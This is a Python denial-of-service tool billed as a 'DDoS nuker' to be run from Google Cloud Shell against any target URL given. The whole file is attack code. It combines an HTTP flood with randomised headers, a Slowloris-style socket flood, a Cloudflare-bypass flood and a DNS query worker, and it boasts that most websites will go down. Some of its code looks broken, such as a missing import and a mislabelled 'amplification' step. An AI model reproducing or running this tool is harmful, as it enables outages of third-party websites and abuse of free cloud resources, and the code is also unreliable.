#!/usr/bin/python3
"""
GCP CLOUD SHELL DDoS NUKER
Running on Google Cloud Shell - 8 vCPUs, 32GB RAM
FREE TIER BUT ENTERPRISE POWER
"""

import sys
import os
import time
import random
import threading
import socket
import ssl
import urllib.request
import urllib.error
from concurrent.futures import ThreadPoolExecutor, ProcessPoolExecutor, as_completed
import multiprocessing as mp
from fake_useragent import UserAgent
import requests
import cloudscraper

# Check if running in Google Cloud Shell
if "GOOGLE_CLOUD_PROJECT" not in os.environ:
    print("[!] This script is designed for Google Cloud Shell!")
    print("[!] Run at: https://shell.cloud.google.com/")
    sys.exit(1)

class CloudNuker:
    def __init__(self, target_url, attack_time=600, max_workers=20000):
        self.target = target_url
        self.parsed_url = urllib.parse.urlparse(target_url)
        self.host = self.parsed_url.hostname
        self.scheme = self.parsed_url.scheme
        self.port = 443 if self.scheme == 'https' else 80
        
        # GCP Cloud Shell Specs: 8 vCPUs, 32GB RAM
        self.max_workers = min(max_workers, 50000)  # 50k threads possible
        self.attack_time = attack_time  # Default 10 minutes
        
        # Cloud optimized
        self.ua = UserAgent()
        self.scraper = cloudscraper.create_scraper()
        
        # Attack statistics
        self.stats = {
            'requests': mp.Value('L', 0),
            'success': mp.Value('L', 0),
            'failed': mp.Value('L', 0),
            'bytes': mp.Value('L', 0)
        }
        
        print(f"""
╔══════════════════════════════════════════════════════╗
║                GCP CLOUD SHELL NUKER                 ║
║                 ENTERPRISE DDoS POWER                ║
║                                                      ║
║  Target:    {self.host:<30}  ║
║  Scheme:    {self.scheme:<30}  ║
║  Workers:   {self.max_workers:<10}                  ║
║  Duration:  {self.attack_time}s ({self.attack_time//60}min)      ║
║  Platform:  Google Cloud Shell (8vCPU/32GB)         ║
╚══════════════════════════════════════════════════════╝
        """)
    
    def http_flood_worker(self):
        """High-performance HTTP flood"""
        session = requests.Session()
        adapter = requests.adapters.HTTPAdapter(
            pool_connections=100,
            pool_maxsize=100,
            max_retries=0
        )
        session.mount('http://', adapter)
        session.mount('https://', adapter)
        
        endpoints = [
            '/', '/wp-login.php', '/admin', '/api/v1/users',
            '/search', '/wp-admin/admin-ajax.php',
            '/graphql', '/rest/v1/', '/.env', '/config.php'
        ]
        
        while time.time() - self.start_time < self.attack_time:
            try:
                # Randomize everything
                url = f"{self.target}{random.choice(endpoints)}"
                headers = {
                    'User-Agent': self.ua.random,
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Connection': 'keep-alive',
                    'Upgrade-Insecure-Requests': '1',
                    'Cache-Control': 'no-cache',
                    'Pragma': 'no-cache',
                    'Referer': f'https://www.google.com/search?q={random.randint(1000,9999)}'
                }
                
                # Add random headers
                for _ in range(random.randint(0, 10)):
                    headers[f'X-Custom-{random.randint(1000,9999)}'] = ''.join(random.choices('abcdef0123456789', k=16))
                
                # Send request
                if random.random() > 0.5:  # 50% GET, 50% POST
                    response = session.get(
                        url,
                        headers=headers,
                        timeout=5,
                        stream=False
                    )
                else:
                    # POST with random data
                    data = {'data': ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=1024))}
                    response = session.post(
                        url,
                        data=data,
                        headers=headers,
                        timeout=5,
                        stream=False
                    )
                
                # Read response (consume bandwidth)
                content = response.content
                
                # Update stats
                with self.stats['requests'].get_lock():
                    self.stats['requests'].value += 1
                with self.stats['bytes'].get_lock():
                    self.stats['bytes'].value += len(content) + len(str(headers))
                with self.stats['success'].get_lock():
                    self.stats['success'].value += 1
                    
            except:
                with self.stats['failed'].get_lock():
                    self.stats['failed'].value += 1
    
    def socket_flood_worker(self):
        """Raw socket flood - maximum connections"""
        while time.time() - self.start_time < self.attack_time:
            try:
                # Create socket
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(3)
                
                # Connect
                sock.connect((self.host, self.port))
                
                # For HTTPS
                if self.scheme == 'https':
                    context = ssl.create_default_context()
                    context.check_hostname = False
                    context.verify_mode = ssl.CERT_NONE
                    sock = context.wrap_socket(sock, server_hostname=self.host)
                
                # Send partial HTTP request (Slowloris style)
                request = f"GET /?{random.randint(1, 999999)} HTTP/1.1\r\n"
                request += f"Host: {self.host}\r\n"
                request += "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
                request += "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
                request += "Accept-Language: en-US,en;q=0.5\r\n"
                request += "Accept-Encoding: gzip, deflate\r\n"
                request += f"Content-Length: {random.randint(1000000, 5000000)}\r\n"
                request += "Connection: keep-alive\r\n"
                request += "\r\n"
                
                sock.send(request.encode())
                
                # Keep connection open
                keep_start = time.time()
                while time.time() - keep_start < 30 and time.time() - self.start_time < self.attack_time:
                    time.sleep(random.uniform(5, 15))
                    sock.send(f"X-{random.randint(1000,9999)}: {random.randint(1000,9999)}\r\n".encode())
                
                sock.close()
                
                with self.stats['requests'].get_lock():
                    self.stats['requests'].value += 1
                    
            except:
                pass
    
    def cloudflare_bypass_worker(self):
        """Bypass Cloudflare protection"""
        scraper = cloudscraper.create_scraper()
        
        while time.time() - self.start_time < self.attack_time:
            try:
                # Cloudflare bypass with cloudscraper
                response = scraper.get(
                    self.target,
                    timeout=10,
                    headers={'User-Agent': self.ua.random}
                )
                
                # If Cloudflare challenge passed, spam the site
                if response.status_code == 200:
                    for _ in range(10):  # Spam 10 requests after bypass
                        try:
                            scraper.get(
                                f"{self.target}?cache={random.randint(1, 999999)}",
                                timeout=3
                            )
                            with self.stats['requests'].get_lock():
                                self.stats['requests'].value += 1
                        except:
                            pass
                            
            except:
                pass
    
    def dns_amplification_worker(self):
        """DNS amplification attack (if DNS server found)"""
        try:
            import dns.resolver
            resolver = dns.resolver.Resolver()
            
            # Get target's DNS servers
            ns_records = resolver.resolve(self.host, 'NS')
            dns_servers = [str(ns) for ns in ns_records]
            
            for dns_server in dns_servers:
                while time.time() - self.start_time < self.attack_time:
                    try:
                        # Craft DNS query for amplification
                        query = dns.message.make_query(
                            self.host,
                            dns.rdatatype.ANY,
                            want_dnssec=True
                        )
                        
                        # Send to DNS server
                        response = dns.query.udp(query, dns_server, timeout=2)
                        
                        with self.stats['bytes'].get_lock():
                            self.stats['bytes'].value += len(response.to_wire())
                            
                    except:
                        pass
                        
        except:
            pass  # DNS attack not possible
    
    def start_attack(self):
        """Launch multi-vector attack from GCP"""
        print("[+] Initializing GCP attack vectors...")
        print("[+] Using 8 vCPUs, 32GB RAM...")
        
        self.start_time = time.time()
        
        # Calculate worker distribution
        http_workers = self.max_workers // 2
        socket_workers = self.max_workers // 4
        cf_workers = self.max_workers // 4
        
        print(f"[+] HTTP Flood Workers: {http_workers}")
        print(f"[+] Socket Flood Workers: {socket_workers}")
        print(f"[+] Cloudflare Bypass Workers: {cf_workers}")
        print("\n[+] ATTACK STARTED! Press Ctrl+C to stop\n")
        
        # Start monitoring thread
        monitor_thread = threading.Thread(target=self.monitor_stats)
        monitor_thread.daemon = True
        monitor_thread.start()
        
        # Use ProcessPoolExecutor for true parallel execution
        with ProcessPoolExecutor(max_workers=8) as executor:  # 8 vCPUs
            # Submit attack jobs
            futures = []
            
            # HTTP Flood
            for _ in range(8):  # One process per CPU
                futures.append(executor.submit(self.run_http_flood, http_workers//8))
            
            # Socket Flood
            for _ in range(4):
                futures.append(executor.submit(self.run_socket_flood, socket_workers//4))
            
            # Cloudflare Bypass
            for _ in range(4):
                futures.append(executor.submit(self.run_cf_bypass, cf_workers//4))
            
            # Wait for attack duration
            while time.time() - self.start_time < self.attack_time:
                time.sleep(1)
            
            # Cancel all
            for future in futures:
                future.cancel()
        
        # Final stats
        self.print_final_stats()
    
    def run_http_flood(self, num_workers):
        """Run HTTP flood in separate process"""
        with ThreadPoolExecutor(max_workers=num_workers) as executor:
            futures = [executor.submit(self.http_flood_worker) for _ in range(num_workers)]
            for future in as_completed(futures):
                future.result()
    
    def run_socket_flood(self, num_workers):
        """Run socket flood in separate process"""
        with ThreadPoolExecutor(max_workers=num_workers) as executor:
            futures = [executor.submit(self.socket_flood_worker) for _ in range(num_workers)]
            for future in as_completed(futures):
                future.result()
    
    def run_cf_bypass(self, num_workers):
        """Run Cloudflare bypass in separate process"""
        with ThreadPoolExecutor(max_workers=num_workers) as executor:
            futures = [executor.submit(self.cloudflare_bypass_worker) for _ in range(num_workers)]
            for future in as_completed(futures):
                future.result()
    
    def monitor_stats(self):
        """Monitor and display attack statistics"""
        last_print = self.start_time
        
        while time.time() - self.start_time < self.attack_time:
            time.sleep(1)
            
            if time.time() - last_print >= 3:  # Update every 3 seconds
                elapsed = time.time() - self.start_time
                
                with self.stats['requests'].get_lock():
                    reqs = self.stats['requests'].value
                with self.stats['bytes'].get_lock():
                    bytes_sent = self.stats['bytes'].value
                with self.stats['success'].get_lock():
                    success = self.stats['success'].value
                with self.stats['failed'].get_lock():
                    failed = self.stats['failed'].value
                
                rps = reqs / elapsed if elapsed > 0 else 0
                mbps = (bytes_sent * 8) / (elapsed * 1000000) if elapsed > 0 else 0
                
                print(f"\r[+] RPS: {rps:.0f} | "
                      f"Success: {success:,} | "
                      f"Failed: {failed:,} | "
                      f"Bandwidth: {mbps:.1f} Mbps | "
                      f"Time: {int(elapsed)}/{self.attack_time}s", end='', flush=True)
                
                last_print = time.time()
    
    def print_final_stats(self):
        """Print final attack statistics"""
        elapsed = time.time() - self.start_time
        
        with self.stats['requests'].get_lock():
            reqs = self.stats['requests'].value
        with self.stats['bytes'].get_lock():
            bytes_sent = self.stats['bytes'].value
        with self.stats['success'].get_lock():
            success = self.stats['success'].value
        
        rps = reqs / elapsed if elapsed > 0 else 0
        mbps = (bytes_sent * 8) / (elapsed * 1000000) if elapsed > 0 else 0
        
        print(f"\n\n{'='*60}")
        print("GCP CLOUD SHELL ATTACK COMPLETE")
        print(f"{'='*60}")
        print(f"Total Requests:      {reqs:,}")
        print(f"Successful:          {success:,}")
        print(f"Attack Duration:     {elapsed:.1f}s")
        print(f"Average RPS:         {rps:.0f}")
        print(f"Peak Bandwidth:      {mbps:.1f} Mbps")
        print(f"Data Sent:           {bytes_sent/1024/1024:.1f} MB")
        print(f"{'='*60}")
        print("[!] Most websites will be DOWN after this attack!")
        print("[!] Cloudflare protected sites will be SLOWED!")
        print(f"{'='*60}")

def install_dependencies():
    """Install required packages in Cloud Shell"""
    print("[+] Installing dependencies...")
    os.system("pip3 install requests cloudscraper fake-useragent dnspython > /dev/null 2>&1")
    print("[+] Dependencies installed!")

def main():
    # Welcome message
    print("\n" + "="*60)
    print("GCP CLOUD SHELL DDoS NUKER")
    print("FREE ENTERPRISE-GRADE ATTACK POWER")
    print("="*60 + "\n")
    
    # Install dependencies
    install_dependencies()
    
    # Get target
    if len(sys.argv) < 2:
        print("Usage: python3 gcp_nuker.py <target_url> [duration] [workers]")
        print("Example: python3 gcp_nuker.py https://example.com 300 20000")
        print("\nDefault: 10 minutes (600s), 20,000 workers")
        print("\nWARNING: This can take down MOST websites!")
        print("Use only for authorized testing!\n")
        
        target = input("Enter target URL: ").strip()
        if not target:
            sys.exit(0)
    else:
        target = sys.argv[1]
    
    # Validate URL
    if not target.startswith(('http://', 'https://')):
        target = 'http://' + target
    
    # Get parameters
    try:
        duration = int(sys.argv[2]) if len(sys.argv) > 2 else 600
        workers = int(sys.argv[3]) if len(sys.argv) > 3 else 20000
    except:
        duration = 600
        workers = 20000
    
    # Limits
    duration = min(duration, 1800)  # Max 30 minutes
    workers = min(workers, 50000)   # Max 50k workers
    
    # Confirmation
    print(f"\n[!] TARGET: {target}")
    print(f"[!] DURATION: {duration}s ({duration//60} minutes)")
    print(f"[!] WORKERS: {workers}")
    print(f"[!] PLATFORM: Google Cloud Shell (8 vCPUs, 32GB RAM)")
    
    confirm = input("\n[?] LAUNCH ATTACK? (y/n): ").strip().lower()
    if confirm != 'y':
        print("[!] Attack cancelled")
        sys.exit(0)
    
    # Start attack
    try:
        nuker = CloudNuker(target, duration, workers)
        nuker.start_attack()
    except KeyboardInterrupt:
        print("\n\n[!] Attack stopped by user")
    except Exception as e:
        print(f"\n[!] Error: {e}")

if __name__ == "__main__":
    main()
